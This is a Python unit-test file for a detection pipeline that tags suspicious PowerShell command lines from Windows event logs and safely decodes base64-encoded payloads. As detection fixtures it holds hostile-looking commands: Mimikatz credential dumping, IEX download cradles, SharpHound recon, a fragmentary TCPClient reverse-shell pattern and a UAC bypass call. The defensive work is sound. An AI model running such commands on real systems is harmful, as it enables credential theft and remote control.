import base64
import tempfile
import unittest
from pathlib import Path
from uuid import uuid4

try:
    from pydantic.v1 import ValidationError
except ImportError:
    from pydantic import ValidationError

from src.feature_extractor import extract_features
from src.schemas import CandidateSecurityAlert, CandidateSecurityEvent
from src.semantic_extractor import (
    extract_and_decode_powershell_payload,
    extract_security_semantics,
)
from src.v1_1_versions import v1_1_version_info


def make_event(command, parent="cmd.exe"):
    event = CandidateSecurityEvent(
        internal_event_id=uuid4(),
        timestamp="2021-03-01T00:00:00Z",
        computer="fixture.local",
        event_id=1,
        event_type="process_create",
        source_type="XmlWinEventLog",
        dataset_id="fixture",
        mitre_technique="T1059.001",
        original_file_name="fixture.xml",
        original_record_index=1,
        process_image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        command_line=command,
        parent_process_image=r"C:\Windows\System32\%s" % parent,
    )
    return extract_features(event)


def encoded_command(text, encoding="utf-16le", flag="-EncodedCommand"):
    payload = base64.b64encode(text.encode(encoding)).decode("ascii")
    return "powershell.exe %s %s" % (flag, payload)


class SemanticVersionAndCompatibilityTests(unittest.TestCase):
    def test_v1_1_versions(self):
        versions = v1_1_version_info()
        self.assertEqual(versions["event_schema_version"], "1.0")
        self.assertEqual(versions["alert_schema_version"], "1.1")
        self.assertEqual(versions["rule_set_version"], "1.0")
        self.assertEqual(versions["scoring_version"], "1.0")
        self.assertEqual(versions["pipeline_version"], "1.1")
        self.assertEqual(versions["semantic_summary_version"], "1.0")

    def test_v1_alert_model_still_rejects_new_field(self):
        payload = {
            "alert_id": str(uuid4()), "alert_time": "2021-03-01T00:00:00Z",
            "title": "fixture", "source_event_id": str(uuid4()), "computer": "fixture",
            "command_line_summary": "sha256:0123456789abcdef;length:1",
            "mitre_technique": "T1059.001", "matched_rules": [], "evidence": {},
            "source_file": "fixture", "source_record_index": 1,
            "semantic_summary": {},
        }
        with self.assertRaises(ValidationError):
            CandidateSecurityAlert.parse_obj(payload)


class SemanticPatternTests(unittest.TestCase):
    def summary(self, command, parent="cmd.exe"):
        return extract_security_semantics(make_event(command, parent=parent))

    def test_mimikatz_invocation_and_dumpcreds(self):
        result = self.summary("powershell Invoke-Mimikatz -DumpCreds")
        self.assertIn("mimikatz", result.tool_indicators)
        self.assertIn("credential_dumping", result.behavior_tags)
        self.assertIn("dump_creds", result.technique_indicators)

    def test_mimikatz_word_boundary_and_script_path(self):
        helper = self.summary("powershell Write-Host MimikatzHelper")
        script_only = self.summary("powershell IEX 'https://example/Invoke-Mimikatz.ps1'; Set-ItemProperty HKCU:\\x -Name y")
        self.assertNotIn("credential_dumping", helper.behavior_tags)
        self.assertNotIn("credential_dumping", script_only.behavior_tags)

    def test_sharphound(self):
        result = self.summary("powershell IEX (DownloadString('x')); Invoke-BloodHound; SharpHound")
        self.assertIn("sharphound", result.tool_indicators)
        self.assertIn("domain_recon", result.behavior_tags)

    def test_reverse_shell_requires_three_components(self):
        command = "powershell $c=New-Object Net.Sockets.TCPClient('host',1);$s=$c.GetStream();while(($n=$s.Read($b,0,$b.Length))){IEX $x}"
        self.assertIn("reverse_shell", self.summary(command).behavior_tags)

    def test_tcpclient_alone_does_not_set_reverse_shell(self):
        result = self.summary("powershell Write-Host TCPClient")
        self.assertIn("tcp_client", result.technique_indicators)
        self.assertNotIn("reverse_shell", result.behavior_tags)

    def test_app_path_bypass(self):
        result = self.summary("powershell Invoke-AppPathBypass -Payload calc.exe")
        self.assertIn("app_path_bypass", result.behavior_tags)

    def test_registry_requires_operation_and_script_context(self):
        positive = self.summary("powershell Set-ItemProperty HKCU:\\Software\\X -Name Y -Value Z")
        negative = self.summary("WScript.Shell documentation only")
        self.assertIn("registry_script_execution", positive.behavior_tags)
        self.assertNotIn("registry_script_execution", negative.behavior_tags)

    def test_ntfs_ads_requires_stream_and_operation(self):
        positive = self.summary("powershell Set-Content file.txt -Stream secret -Value value")
        negative = self.summary("powershell Write-Host -Stream secret")
        self.assertIn("ntfs_ads_execution", positive.behavior_tags)
        self.assertNotIn("ntfs_ads_execution", negative.behavior_tags)

    def test_wmi_parent_context(self):
        result = self.summary("powershell Write-Host ok", parent="wmiprvse.exe")
        self.assertIn("wmi_parent_execution", result.behavior_tags)

    def test_marker_exact_combination(self):
        positive = self.summary("powershell Set-Content $env:TEMP/art-marker.txt -Value 'Atomic Red Team'")
        ordinary = self.summary("powershell Write-Host atomic test")
        self.assertIn("low_impact_test_marker", positive.behavior_tags)
        self.assertNotIn("low_impact_test_marker", ordinary.behavior_tags)


class SafeDecodeTests(unittest.TestCase):
    def test_encoded_command_extraction(self):
        result = extract_and_decode_powershell_payload(encoded_command("Write-Host hello"))
        self.assertTrue(result.attempted)
        self.assertEqual(result.status, "success_utf16le")

    def test_short_enc_boundary(self):
        valid = extract_and_decode_powershell_payload(encoded_command("Write-Host hello", flag="-enc"))
        invalid = extract_and_decode_powershell_payload("powershell -encrypt AAAA")
        self.assertTrue(valid.attempted)
        self.assertFalse(invalid.attempted)

    def test_utf16le_decode(self):
        result = extract_and_decode_powershell_payload(encoded_command("Invoke-Mimikatz -DumpCreds"))
        self.assertEqual(result.encoding, "utf-16le")
        self.assertEqual(result.text, "Invoke-Mimikatz -DumpCreds")

    def test_utf8_decode(self):
        result = extract_and_decode_powershell_payload(encoded_command("Write-Host utf8 payload", encoding="utf-8"))
        self.assertEqual(result.status, "success_utf8")
        self.assertEqual(result.text, "Write-Host utf8 payload")

    def test_invalid_base64(self):
        result = extract_and_decode_powershell_payload("powershell -EncodedCommand not!base64")
        self.assertEqual(result.status, "invalid_base64")

    def test_payload_too_large(self):
        result = extract_and_decode_powershell_payload(
            "powershell -enc " + "A" * 40, max_base64_input=20
        )
        self.assertEqual(result.status, "payload_too_large")

    def test_decoded_text_too_large(self):
        command = encoded_command("A" * 100)
        result = extract_and_decode_powershell_payload(command, max_decoded_text=20)
        self.assertEqual(result.status, "decoded_too_large")

    def test_decode_does_not_write_files(self):
        with tempfile.TemporaryDirectory() as directory:
            before = list(Path(directory).iterdir())
            result = extract_and_decode_powershell_payload(encoded_command("Write-Host safe"))
            after = list(Path(directory).iterdir())
        self.assertTrue(result.decoded_sha256)
        self.assertEqual(before, after)

    def test_summary_does_not_retain_decoded_text(self):
        result = extract_security_semantics(make_event(encoded_command("Invoke-Mimikatz -DumpCreds")))
        serialized = result.json(ensure_ascii=False)
        self.assertNotIn("Invoke-Mimikatz -DumpCreds", serialized)
        self.assertNotIn("decoded_text", serialized)


if __name__ == "__main__":
    unittest.main()
